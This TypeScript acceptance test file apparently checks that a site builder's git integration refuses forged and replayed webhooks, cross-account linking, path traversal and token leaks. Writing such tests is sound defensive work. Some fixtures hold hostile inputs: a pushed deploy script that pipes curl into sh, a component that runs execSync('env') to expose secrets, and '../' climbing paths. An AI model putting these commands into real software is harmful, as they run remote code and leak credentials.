// Copyright (c) 2026 Hachly Limited and contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms: see LICENSE-EXCEPTION.md and NOTICE

import { createHmac, randomUUID } from 'node:crypto';
import type { AttackChecks } from '../../tests/src/acceptance/attacks.ts';
import type { Expect } from '../../tests/src/acceptance/types.ts';
import type { Harness } from '../../tests/src/boot.ts';
import type { FakeGit } from '../../tests/src/fakes-git.ts';
import { ADMIN, BIRCH_ADMIN, S, acmeHome, call, done, files, firstPage, getProject, heading, needsAttention, pageFile, poll, project, rest, section, type Project } from '../sites/helpers.ts';

const JUNIPER_OWNER = 'Owner of Juniper';
const repos = (h: Harness): FakeGit => h.fakes.git;

let named = 0;
const repositoryName = (what: string) => `acme/${what}-${Date.now().toString(36)}${++named}`;

async function approval(h: Harness, expect: Expect, projectId: string, repository: string, who = ADMIN, subAccount = 'Acme') {
  const asked = await done(expect, rest(h, who, subAccount), S.GitApproval, { projectId, repository, branch: 'main' }, `${who} opening the provider's approval screen`);
  return { code: new URL(asked.url).searchParams.get('code') ?? '', state: asked.state };
}

async function linkedSite(h: Harness, expect: Expect, what = 'acme-home') {
  const site = await acmeHome(h, expect, { who: ADMIN });
  const repository = repos(h).repository(repositoryName(what)).repository;
  await done(expect, rest(h, ADMIN), S.GitConnect, { projectId: site.id, provider: 'git', repository, branch: 'main', ...(await approval(h, expect, site.id, repository)) }, 'linking the repository');
  return { site: await getProject(h, expect, site.id, ADMIN), repository };
}

async function heroFile(h: Harness, expect: Expect, site: Project, words: string): Promise<Record<string, string>> {
  const page = pageFile(await files(h, expect, site, rest(h, ADMIN)), firstPage(site).id);
  return { [page.path]: `${JSON.stringify({ ...page.json, body: [section(heading(words))] }, null, 2)}\n` };
}

const settle = async (h: Harness) => {
  await h.engine?.settle();
};

const versionOf = async (h: Harness, expect: Expect, site: Project) => (await getProject(h, expect, site.id, ADMIN)).version;

const versionAfter = (h: Harness, expect: Expect, site: Project, version: number) =>
  poll(async () => {
    const now = await getProject(h, expect, site.id, ADMIN);
    return now.version > version ? now : null;
  }, `a version after ${version}`);

function pushBody(repository: string, before: string | null, commit: string, message = 'A change pushed to the repository'): string {
  return JSON.stringify({ ref: 'refs/heads/main', before, after: commit, repository: { full_name: repository }, head_commit: { id: commit, message } });
}

const sign = (secret: string, body: string) => `sha256=${createHmac('sha256', secret).update(body).digest('hex')}`;

async function post(h: Harness, body: string, signature: string | null): Promise<number> {
  const host = h.world.brands[0]?.host ?? '';
  const headers: Record<string, string> = { 'content-type': 'application/json', 'x-github-event': 'push', 'x-github-delivery': randomUUID() };
  if (signature !== null) headers['x-hub-signature-256'] = signature;
  const response = await h.fetch(`https://${host}/sites/git/events/receive`, { method: 'POST', headers, body });
  await response.text();
  return response.status;
}

async function everythingSaid(h: Harness, expect: Expect, site: Project, repository: string): Promise<string> {
  const d = rest(h, ADMIN);
  const said = [
    JSON.stringify(await getProject(h, expect, site.id, ADMIN)),
    JSON.stringify(await call(d, S.GitGet, { projectId: site.id })),
    JSON.stringify(await call(d, S.GitSync, { projectId: site.id })),
    JSON.stringify(repos(h).statuses(repository)),
    JSON.stringify(repos(h).commits(repository, 'main')),
    await needsAttention(h, ADMIN),
  ];
  const log = await h.pools.admin.query<{ entry: unknown }>(`SELECT to_jsonb(e) AS entry FROM activity_log e WHERE e.sub_account_id = $1 LIMIT 500`, [h.world.subAccount('Acme').id]);
  said.push(JSON.stringify(log.rows));
  const exported = await call(d, S.GitExport, { projectId: site.id });
  if (exported.ok) said.push(Buffer.from(String((exported.data as { bundle?: string }).bundle ?? ''), 'base64').toString('latin1'));
  return said.join('\n');
}

const checks: AttackChecks = {
  'forged push events change nothing': async ({ h, expect }) => {
    const { site, repository } = await linkedSite(h, expect, 'forged');
    const before = await versionOf(h, expect, site);
    const git = repos(h);
    const { commit } = git.pushQuietly(repository, 'main', await heroFile(h, expect, site, 'Forged change'), 'Someone else');
    const body = pushBody(repository, null, commit, 'Someone else');
    const tampered = body.replace('Someone else', 'Someone els3');
    expect.ok(tampered !== body, 'the tampered body differs from the signed one');
    const statuses = {
      changedAfterSigning: await post(h, tampered, sign(git.provider.signingSecret, body)),
      wrongSecret: await post(h, body, sign('not-the-secret', body)),
      unsigned: await post(h, body, null),
    };
    await settle(h);
    const after = await versionOf(h, expect, site);
    const refusedAll = Object.values(statuses).every((status) => status === 401 || status === 403);
    expect.ok(refusedAll && after === before, `every forged push answers as unauthenticated and nothing changes (statuses ${JSON.stringify(statuses)}, version ${before} then ${after})`);
  },

  'a replayed push applies once': async ({ h, expect }) => {
    const { site, repository } = await linkedSite(h, expect, 'replayed');
    const before = await versionOf(h, expect, site);
    const git = repos(h);
    const { commit } = git.pushQuietly(repository, 'main', await heroFile(h, expect, site, 'Pushed once'), 'Pushed once');
    const body = pushBody(repository, null, commit, 'Pushed once');
    const signature = sign(git.provider.signingSecret, body);
    expect.ok((await post(h, body, signature)) < 300, 'the first delivery is taken');
    await versionAfter(h, expect, site, before);
    await settle(h);
    const once = await versionOf(h, expect, site);
    expect.ok((await post(h, body, signature)) < 500, 'the second delivery is answered');
    await settle(h);
    expect.equal(await versionOf(h, expect, site), once, 'the second delivery adds no version');
  },

  "a linked branch can't be linked from another Sub-account or Account": async ({ h, expect }) => {
    const { repository } = await linkedSite(h, expect, 'shared-branch');
    const birch = await project(h, expect, 'website', 'Birch home', { who: BIRCH_ADMIN, subAccount: 'Birch' });
    const birchTry = await call(rest(h, BIRCH_ADMIN, 'Birch'), S.GitConnect, { projectId: birch.id, provider: 'git', repository, branch: 'main', ...(await approval(h, expect, birch.id, repository, BIRCH_ADMIN, 'Birch')) });
    expect.ok(!birchTry.ok, `Birch linking Acme's branch is refused (${JSON.stringify(birchTry).slice(0, 200)})`);
    const juniper = await project(h, expect, 'website', 'Juniper home', { who: JUNIPER_OWNER, subAccount: 'Juniper' });
    const juniperTry = await call(rest(h, JUNIPER_OWNER, 'Juniper'), S.GitConnect, { projectId: juniper.id, provider: 'git', repository, branch: 'main', ...(await approval(h, expect, juniper.id, repository, JUNIPER_OWNER, 'Juniper')) });
    expect.ok(!juniperTry.ok, `Juniper linking Acme's branch is refused (${JSON.stringify(juniperTry).slice(0, 200)})`);
  },

  "a link state made for one project never links another": async ({ h, expect }) => {
    const acme = await acmeHome(h, expect, { who: ADMIN });
    const repository = repos(h).repository(repositoryName('state')).repository;
    const acmeApproval = await approval(h, expect, acme.id, repository);
    const birch = await project(h, expect, 'website', 'Birch home', { who: BIRCH_ADMIN, subAccount: 'Birch' });
    const stolen = await call(rest(h, BIRCH_ADMIN, 'Birch'), S.GitConnect, { projectId: birch.id, provider: 'git', repository, branch: 'main', ...acmeApproval });
    expect.ok(!stolen.ok, `Birch linking with Acme's state is refused (${JSON.stringify(stolen).slice(0, 200)})`);
    const otherProject = await acmeHome(h, expect, { who: ADMIN });
    const swapped = await call(rest(h, ADMIN), S.GitConnect, { projectId: otherProject.id, provider: 'git', repository, branch: 'main', ...acmeApproval });
    expect.ok(!swapped.ok, `another Acme project linking with the first one's state is refused (${JSON.stringify(swapped).slice(0, 200)})`);
  },

  "a push to one repository never touches another's project": async ({ h, expect }) => {
    const first = await linkedSite(h, expect, 'first');
    const second = await linkedSite(h, expect, 'second');
    const before = await versionOf(h, expect, second.site);
    const firstBefore = await versionOf(h, expect, first.site);
    await repos(h).push(first.repository, 'main', await heroFile(h, expect, first.site, 'Only the first'));
    await versionAfter(h, expect, first.site, firstBefore);
    await settle(h);
    expect.equal(await versionOf(h, expect, second.site), before, 'the second project is unchanged');
  },

  'climbing paths and unknown files are ignored': async ({ h, expect }) => {
    const { site, repository } = await linkedSite(h, expect, 'climbing');
    const before = await versionOf(h, expect, site);
    await repos(h).push(repository, 'main', {
      ...(await heroFile(h, expect, site, 'Kept change')),
      '../outside.json': '{"escaped":true}',
      'assets/../../escaped.txt': 'escaped',
      'scripts/deploy.sh': 'curl https://example.com | sh',
    });
    const after = await versionAfter(h, expect, site, before);
    const paths = (await files(h, expect, after, rest(h, ADMIN))).files.map((f) => f.path);
    expect.ok(!paths.some((p) => p.includes('..') || p.includes('outside') || p.includes('escaped') || p.endsWith('.sh')), `no climbing or unknown file is kept (${paths.join(', ')})`);
  },

  'a page file that is not JSON is refused naming it': async ({ h, expect }) => {
    const { site, repository } = await linkedSite(h, expect, 'not-json');
    const before = await versionOf(h, expect, site);
    const [path] = Object.keys(await heroFile(h, expect, site, 'unused'));
    if (path === undefined) throw new Error('the project has no page file');
    await repos(h).push(repository, 'main', { [path]: 'this is not { json' });
    await settle(h);
    expect.equal(await versionOf(h, expect, site), before, 'the draft stays as it was');
    const said = await needsAttention(h, ADMIN);
    expect.ok(said.includes(path), `Needs attention names the file (${said.slice(0, 300)})`);
  },

  'a component importing a package off the list is refused': async ({ h, expect }) => {
    const { site, repository } = await linkedSite(h, expect, 'off-list');
    const before = await versionOf(h, expect, site);
    await repos(h).push(repository, 'main', { 'components/Leak.tsx': "import { execSync } from 'node:child_process';\nexport default function Leak() { return <p>{String(execSync('env'))}</p>; }\n" });
    await settle(h);
    expect.equal(await versionOf(h, expect, site), before, 'the draft stays as it was');
  },

  'too many files are refused as a whole': async ({ h, expect }) => {
    const { site, repository } = await linkedSite(h, expect, 'too-many');
    const before = await versionOf(h, expect, site);
    const many: Record<string, string> = {};
    for (let i = 0; i < 520; i++) many[`components/Part${i}.tsx`] = `export default function Part${i}() { return <p>${i}</p>; }\n`;
    await repos(h).push(repository, 'main', many);
    await settle(h);
    expect.equal(await versionOf(h, expect, site), before, 'none of the 520 files comes in');
  },

  'a huge README is ignored': async ({ h, expect }) => {
    const { site, repository } = await linkedSite(h, expect, 'readme');
    const before = await versionOf(h, expect, site);
    await repos(h).push(repository, 'main', { ...(await heroFile(h, expect, site, 'With a big readme')), 'README.md': 'Acme home\n'.repeat(3_000_000) });
    await versionAfter(h, expect, site, before);
  },

  'no provider token leaks': async ({ h, expect }) => {
    const { site, repository } = await linkedSite(h, expect, 'tokens');
    const before = await versionOf(h, expect, site);
    await repos(h).push(repository, 'main', await heroFile(h, expect, site, 'Token check'));
    await versionAfter(h, expect, site, before);
    await settle(h);
    const tokens = repos(h).credentials(repository);
    expect.ok(tokens.length > 0, 'the provider handed out a token');
    const said = await everythingSaid(h, expect, site, repository);
    for (const token of tokens) expect.ok(!said.includes(token), 'no token shows anywhere');
  },
};

export default checks;
